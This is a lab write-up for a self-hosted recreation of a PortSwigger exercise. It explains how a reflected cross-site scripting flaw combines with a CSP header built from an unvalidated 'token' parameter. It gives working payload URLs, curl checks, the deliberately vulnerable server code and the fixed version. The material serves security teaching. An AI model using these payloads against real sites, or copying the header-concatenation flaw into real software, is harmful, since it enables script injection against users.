# Lab: Reflected XSS protected by CSP, with CSP bypass

> **PortSwigger Web Security Academy — EXPERT** · white-box reimplementation (Node.js/Express + Docker)
>
> **Original lab ID format:** `https://YOUR-LAB-ID.web-security-academy.net/`
> **Objective:** perform a cross-site scripting attack that **bypasses the CSP** and calls the `alert()` function.
> **Note from PortSwigger:** *the intended solution to this lab is only possible in Chrome.*

A hands-on, white-box recreation: instead of black-box clicking, you read the exact source that makes this lab solvable, trace the data flow, chain the two flaws, and then reproduce the official solution byte-for-byte against your own container.

---

## 1. TL;DR — run it

```bash
docker compose up --build
```

| Service | URL | What it runs |
|---|---|---|
| `lab` | http://localhost:3000 | **Vulnerable** server (`server.js`) — attack this one |
| `lab-secure` | http://localhost:3001 | **Fixed** server (`secure-server.js`) — compare, see the fixes |

No Docker? `npm install && npm start` (Node ≥ 18).

```bash
# Rebuild after editing code
docker compose up --build -d
# Watch logs (CSP violation reports appear here)
docker compose logs -f lab
```

---

## 2. The challenge

The app is a search page. The search term is reflected into the response —
and the reflection is **unencoded**, so it is a textbook reflected XSS:

```
GET /?search=<script>alert(1)</script>
→ <h1>0 search results for '<script>alert(1)</script>'</h1>
```

A CSP normally neutralises that. Every response carries:

```
Content-Security-Policy: script-src 'self'; report-uri /csp-report?token=<token>
```

`script-src 'self'` blocks inline scripts, so the naive payload does nothing.
But the `token` inside `report-uri` is **attacker-controlled**, and it is
concatenated into the header with no validation — which leaks a way to
rewrite the entire policy. That is the **CSP bypass**.

Start here:

```
http://localhost:3000/?search=%3Cscript%3Ealert(1)%3C%2Fscript%3E
```

Firefox users: the solve below relies on the CSP Level 3 `script-src-elem`
directive, which Firefox does not implement — the injected directive is
ignored there and the fallback `script-src 'self'` still blocks the payload.
**Use Chrome** (see §6 for why).

---

## 3. Step-by-step solution (mirrors the official one)

### Step 1 — confirm the reflection and see CSP block it

Put the official "warm-up" payload in the search box:

```
<img src=1 onerror=alert(1)>
```

URL-encoded:

```
http://localhost:3000/?search=%3Cimg%20src%3D1%20onerror%3Dalert(1)%3E
```

The `<img>` is reflected raw into the `<h1>`, `src=1` fails to load, the
`onerror` handler fires — and **nothing happens**. Chrome's devtools console
shows the violation:

```
Refused to execute inline event handler because it violates the following
Content Security Policy directive: "script-src 'self'".
```

Why? Inline **event handlers** are governed by `script-src-attr`, which is
not set, so it falls back to `script-src 'self'` — and `'self'` does not
allow inline handlers. The CSP did its job.

### Step 2 — read the response header and spot the injection point

Look at the HTTP response (Burp Proxy → response → headers, or DevTools →
Network → document → Headers):

```
Content-Security-Policy: script-src 'self'; report-uri /csp-report?token=
```

`report-uri` contains a parameter called **`token`** — and the token you send
in the request URL appears in the header verbatim. Try it:

```
http://localhost:3000/?search=test&token=HELLO
```

Header becomes `... report-uri /csp-report?token=HELLO`. The header is built
by string concatenation, so a `;` in the token simply **terminates** the
`report-uri` directive and starts a new one. That is CSP injection.

### Step 3 — inject a directive that allows inline `<script>` elements

CSP Level 3 splits script restrictions into two independent directives:

| Directive | Governs | Fallback chain |
|---|---|---|
| `script-src-elem` | `<script>` **elements** (inline + external) | `script-src-elem` → `script-src` → `default-src` |
| `script-src-attr` | inline **event handlers** (`onerror=...`, `onclick=...`) | `script-src-attr` → `script-src` → `default-src` |

Because `script-src-elem` was never set, it falls back to `script-src 'self'`
— that is what blocked the `<img onerror>` payload. Injecting a
`script-src-elem` directive **overrides** that fallback for script elements
only. Give it `'unsafe-inline'` and inline `<script>` blocks become legal.

The token:

```
token=;script-src-elem 'unsafe-inline'
```

And the search payload must be a `<script>` **element** (not an event
handler — those stay blocked under `script-src-attr`):

```
search=<script>alert(1)</script>
```

Full URL (URL-encoding: spaces `%20`, quotes `%27`):

```
http://localhost:3000/?search=%3Cscript%3Ealert(1)%3C%2Fscript%3E&token=;script-src-elem%20%27unsafe-inline%27
```

The served header is now:

```
Content-Security-Policy: script-src 'self'; report-uri /csp-report?token=;script-src-elem 'unsafe-inline'
```

⇒ three directives — and the third one, smuggled in by the attacker, allows
inline script elements. **`alert(1)` fires.** (A CSP violation report for the
still-blocked pieces, if any, is POSTed to `/csp-report` and printed by the
server to its logs.)

### Step 4 — "Submit solution"

Click **Submit solution** in the header → the green
*"Congratulations, you solved the lab!"* banner appears.

> ⚠ Fair warning about this button: in the real academy, the platform detects
> `alert()` via server-side instrumentation of the page. This reimplementation
> ships **no** page scripts (any script we loaded would itself be governed by
> the CSP and would muddy the experiment), so the button is a *self-declared*
> confirmation: you click it after personally observing the alert fire. The
> `/reset` link clears the banner so you can replay the whole chain.

---

## 4. White-box: what the vulnerable code actually looks like

Everything below is in [`server.js`](server.js) — study the comments in
place. The two flaws, minimised:

```js
// FLAW #2 — CSP built by string concatenation, token embedded verbatim
function buildCspHeader(token) {
    return `script-src 'self'; report-uri /csp-report?token=${token}`;
}

app.get('/', (req, res) => {
    const search = req.query.search || '';
    const token  = req.query.token  || '';

    // FLAW #1 — raw reflection into HTML (the JSP <%= ... %> equivalent)
    const html = pageTemplate({ search, labSolved });
    //      ... <h1>0 search results for '${search}'</h1>  ← unencoded sink

    res.set('Content-Security-Policy', buildCspHeader(token));
    res.send(html);
});
```

**Data flow of the attack:**

```
attacker URL
   │  ?search=<script>alert(1)</script>
   │  &token=;script-src-elem 'unsafe-inline'
   ▼
GET /
   ├─ search ──► pageTemplate() ──► <h1>...'<script>alert(1)</script>'...</h1>   (XSS sink)
   └─ token  ──► buildCspHeader() ──► CSP header contains attacker directive    (policy rewritten)
                                                │
                                                ▼
                                   browser parses policy:
                                   ① script-src 'self'
                                   ② report-uri /csp-report?token=
                                   ③ script-src-elem 'unsafe-inline'   ← smuggled in
                                                │
                                                ▼
                                   inline <script>alert(1)</script> now allowed → alert() fires
```

Why the *first* payload (`<img onerror>`) cannot be saved by the same
injection: `onerror` is an event handler → `script-src-attr` → falls back to
`script-src 'self'` → still blocked. The injected directive only relaxes
**script elements**, so the payload **must** be a `<script>` element. This is
the core lesson of the lab: *knowing which CSP directive governs which sink
is what makes or breaks a bypass.*

---

## 5. CSP deep-dive (the concepts behind the lab)

1. **Directives and the fallback chain.** A resource type is governed by its
   most specific directive; if absent, by `script-src`/`style-src` etc.; if
   those are absent, by `default-src`. `script-src-elem` and
   `script-src-attr` (CSP3) split `script-src` in two.
2. **`'unsafe-inline'` is scoped.** It relaxes *inline* resources only —
   never external URLs, and only for the directive it appears in.
3. **String-concatenated headers are code.** Any header value built from user
   input is an injection surface. CSP values are header values with `;` as a
   structure separator — exactly like SQL uses `;`, HTML uses `<`, etc.
4. **`report-uri` / `report-to` are part of the attack surface.** Reporting
   directives carry their own parameters; if any parameter is
   attacker-controlled and unvalidated, it is a policy-injection primitive.
5. **Defence in depth:** a nonce-based policy (`script-src 'nonce-...'`) or
   hash-based allowlist, plus `'strict-dynamic'`, renders this whole class of
   fallback-based bypasses ineffective.

---

## 6. Why "only possible in Chrome"?

The solve relies on the **CSP Level 3** directive `script-src-elem`:

- **Chrome** implements `script-src-elem`/`script-src-attr` → the injected
  directive is honoured, inline scripts become allowed. **Lab solved.**
- **Firefox** (at the time of writing) does not implement these directives →
  `script-src-elem 'unsafe-inline'` is parsed as an unknown directive and
  dropped; the fallback chain keeps `script-src 'self'` in force, and the
  inline `<script>` remains blocked.
- Other CTF flavour: the lab tests your knowledge that the *browser's*
  directive support is part of the attack surface — a bypass that works in
  one engine may be a no-op in another.

---

## 7. Verification without a browser

```bash
# 1) Baseline CSP header
curl -sI 'http://localhost:3000/?search=test&token=abc123' | grep -i content-security-policy
# Content-Security-Policy: script-src 'self'; report-uri /csp-report?token=abc123

# 2) Raw reflection (XSS sink) is present
curl -s 'http://localhost:3000/?search=%3Cscript%3Ealert(1)%3C%2Fscript%3E' \
  | grep '0 search results'
# <h1>0 search results for '<script>alert(1)</script>'</h1>

# 3) The injection rewrites the policy
curl -sI "http://localhost:3000/?search=test&token=;script-src-elem%20'unsafe-inline'" \
  | grep -i content-security-policy
# Content-Security-Policy: script-src 'self'; report-uri /csp-report?token=;script-src-elem 'unsafe-inline'

# 4) CSP violation reports are logged server-side
#    (open the <img onerror> URL in Chrome, then read `docker compose logs -f lab`)
```

The final two steps — *does the alert actually fire?* — need a browser
(Chrome), because CSP is enforced client-side.

---

## 8. The fixes ([`secure-server.js`](secure-server.js))

The secure build (port **3001**) applies the two fixes one-for-one:

```js
// FIX #2 — token is allowlisted before it ever reaches the header
const TOKEN_ALLOWLIST = /^[A-Za-z0-9_-]{8,64}$/;

function sanitizeToken(rawToken) {
    if (!rawToken) return '';
    return TOKEN_ALLOWLIST.test(rawToken) ? rawToken : '';
}

// FIX #1 — the <h1> reflection is encoded:
// <h1>0 search results for '${escapeHtml(search)}'</h1>
```

What changes, observably:

| Attack input | Vulnerable (3000) | Fixed (3001) |
|---|---|---|
| `?search=<img src=1 onerror=alert(1)>` | reflected, alert **blocked** by CSP | reflected as inert text `&lt;img …&gt;` |
| `?search=<script>alert(1)</script>&token=;script-src-elem 'unsafe-inline'` | **alert fires** | token dropped (fails allowlist), payload inert |
| `?search=hello&token=VALIDTOKEN123` | token echoed in header | token echoed in header (benign) |

Production-grade defence in depth goes further — see the header comment in
`secure-server.js`: server-issued opaque tokens (never client-supplied),
nonce/hash-based `script-src` with `'strict-dynamic'`, `default-src 'none'`
with focused source lists, and `report-to` with a fixed value.

---

## 9. Learning checklist

- [ ] Explain why `<img onerror>` is blocked although the page reflects raw HTML.
- [ ] Explain how a `;` inside the `token` parameter changes the policy.
- [ ] Explain the difference between `script-src-elem` and `script-src-attr`
      and their fallback chains.
- [ ] Explain why the winning payload must be a `<script>` element and not an
      event handler.
- [ ] Explain why the lab is Chrome-only.
- [ ] Reproduce the official solution URL against `localhost:3000`.

---

*White-box reimplementation for the [PortSwigger Labs write-ups
collection](../../README.md). Source: PortSwigger Web Security Academy —
[Reflected XSS protected by CSP, with CSP bypass](https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-reflected-xss-protected-by-csp-with-csp-bypass).*